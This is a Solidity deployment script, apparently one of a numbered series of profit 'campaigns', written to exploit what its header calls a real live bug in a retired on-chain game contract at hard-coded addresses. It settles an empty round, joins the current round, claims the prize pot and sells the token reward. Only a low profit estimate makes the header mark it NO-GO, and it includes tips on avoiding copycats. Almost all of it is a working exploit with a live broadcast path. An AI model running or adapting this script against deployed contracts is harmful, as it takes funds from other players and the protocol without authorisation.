// SPDX-License-Identifier: MIT
pragma solidity 0.8.26;

interface Vm {
    function envUint(string calldata) external view returns (uint256);
    function envOr(string calldata, uint256) external view returns (uint256);
    function addr(uint256) external view returns (address);
    function startBroadcast(uint256) external;
    function stopBroadcast() external;
}

interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
}

interface IOldArena {
    function pot(uint256) external view returns (uint256);
    function currentRound() external view returns (uint256);
    function roundEnd(uint256) external view returns (uint256);
    function SETTLE_DELAY() external view returns (uint256);
    function playerCount(uint256) external view returns (uint256);
    function pendingFlips(uint256) external view returns (uint256);
    function result(uint256) external view returns (
        bool settled, address[3] memory top, int256[3] memory topPoints,
        uint256[3] memory prize, bool[3] memory claimed, address king,
        uint256 kingReign, uint256 kingPrize, bool kingClaimed
    );
    function settle(uint256 round, uint256 maxPlayers) external returns (bool done);
    function play(uint8 move, uint256 minOut, address referrer) external payable;
    function claim(uint256 round) external;
    function buybackReserve() external view returns (uint256);
}

struct PoolKey {
    address currency0;
    address currency1;
    uint24 fee;
    int24 tickSpacing;
    address hooks;
}

interface IHookrRouter {
    struct Swap {
        PoolKey key;
        bool zeroForOne;
        int128 amountSpecified;
        uint128 amountBound;
        uint160 sqrtPriceLimitX96;
        address recipient;
        uint256 deadline;
    }
    function swap(Swap calldata params, address engagement, uint256[] calldata campaigns)
        external payable returns (uint256 amountIn, uint256 amountOut);
}

/// @title EX-185 PFWA Sherwood retired-arena capture package (Robinhood Chain 4663)
/// @notice NO-GO: live bug is real but max net after all costs (3 rolling rounds, PFWA sell,
/// gas, Across funding/repatriation) is ~$2.97, below the $5 campaign threshold. Gross infinite
/// prize ceiling is 0.002601274312729560 ETH (~$4.01) at $1541/ETH. This script is guarded:
/// default DRY_RUN=1 performs views/preflight only and returns without broadcasting. Broadcast
/// requires DRY_RUN=0 and PRIVATE_KEY in env (never put keys in files). STAGE=1 settles empty
/// round 0 and plays 0.001 ETH in the current round; STAGE=2 (after roundEnd+900s) settles,
/// claims, and sells the PFWA bag back through HookrRouter. Run near a round boundary to
/// minimise copycat exposure.
contract Ex185Capture {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));

    address constant ARENA = 0x097AcFfB2B247d9492983b3eb1F4a57820D1BAD1;
    address constant PFWA = 0xa934bA4F59070149d37A93F8A002Af79BAe35563;
    address constant HOOKR = 0xC2Bc9a3fe6c4Ce8C2F7EB4655b0869b01D8c93C9;
    address constant HOOKR_ROOT = 0x89c9FB50d1f03192230FFB1c279BB6E7d3Fe6aCc;
    bytes32 constant ARENA_CODEHASH = 0x17d4fe7feccc8418460316267d8dccb6646460e4f4d7af2cbd847854a41d586a;
    uint160 constant MAX_SQRT = 1461446703485210103287273052203988822378723970342;

    event Plan(uint256 stage, uint256 round, uint256 pot0, uint256 livePot, uint256 players, bool dryRun, string note);

    function run() external {
        require(block.chainid == 4663, "wrong chain id: need Robinhood Chain 4663");
        require(ARENA.code.length > 0 && ARENA.codehash == ARENA_CODEHASH, "Arena codehash changed");
        uint256 stage = vm.envOr("STAGE", uint256(1));
        bool dryRun = vm.envOr("DRY_RUN", uint256(1)) != 0;
        IOldArena arena = IOldArena(ARENA);
        uint256 cr = arena.currentRound();

        if (stage == 1) {
            (bool r0Settled,,,,,,,,) = arena.result(0);
            require(!r0Settled, "round 0 already settled; opportunity gone");
            require(arena.playerCount(0) == 0 && arena.pendingFlips(0) == 0, "round 0 not empty");
            require(arena.pot(0) > 0, "pot(0) is zero");
            require(block.timestamp >= arena.roundEnd(0) + arena.SETTLE_DELAY(), "round 0 not settleable");
            emit Plan(1, cr, arena.pot(0), arena.pot(cr), arena.playerCount(cr), dryRun, "settle(0,100) then play 0.001 ETH in current round");
            if (dryRun) return;
            uint256 pk = vm.envUint("PRIVATE_KEY");
            require(pk != 0, "PRIVATE_KEY required");
            vm.startBroadcast(pk);
            arena.settle(0, 100);
            arena.play{value: 0.001 ether}(0, 0, address(0));
            vm.stopBroadcast();
        } else if (stage == 2) {
            uint256 round = vm.envUint("ROUND");
            require(round > 0 && round <= cr, "bad ROUND");
            require(block.timestamp >= arena.roundEnd(round) + arena.SETTLE_DELAY(), "round not past end+SETTLE_DELAY");
            (bool settled,,,uint256[3] memory prize,, address king,,,) = arena.result(round);
            require(settled || arena.playerCount(round) > 0, "no player in round");
            emit Plan(2, round, arena.pot(0), arena.pot(round), arena.playerCount(round), dryRun, "settle(round,100), claim, sell PFWA via HookrRouter");
            if (dryRun) return;
            uint256 pk = vm.envUint("PRIVATE_KEY");
            require(pk != 0, "PRIVATE_KEY required");
            address sender = vm.addr(pk);
            vm.startBroadcast(pk);
            if (!settled) arena.settle(round, 100);
            arena.claim(round);
            uint256 bal = IERC20(PFWA).balanceOf(sender);
            if (bal > 0) {
                IERC20(PFWA).approve(HOOKR, type(uint256).max);
                IHookrRouter.Swap memory s = IHookrRouter.Swap({
                    key: PoolKey({currency0: address(0), currency1: PFWA, fee: 8388608, tickSpacing: 200, hooks: HOOKR_ROOT}),
                    zeroForOne: false,
                    amountSpecified: -int128(int256(bal)),
                    amountBound: 1,
                    sqrtPriceLimitX96: MAX_SQRT - 1,
                    recipient: sender,
                    deadline: block.timestamp
                });
                IHookrRouter(HOOKR).swap(s, address(0), new uint256[](0));
            }
            vm.stopBroadcast();
        } else {
            revert("STAGE must be 1 or 2");
        }
    }
}
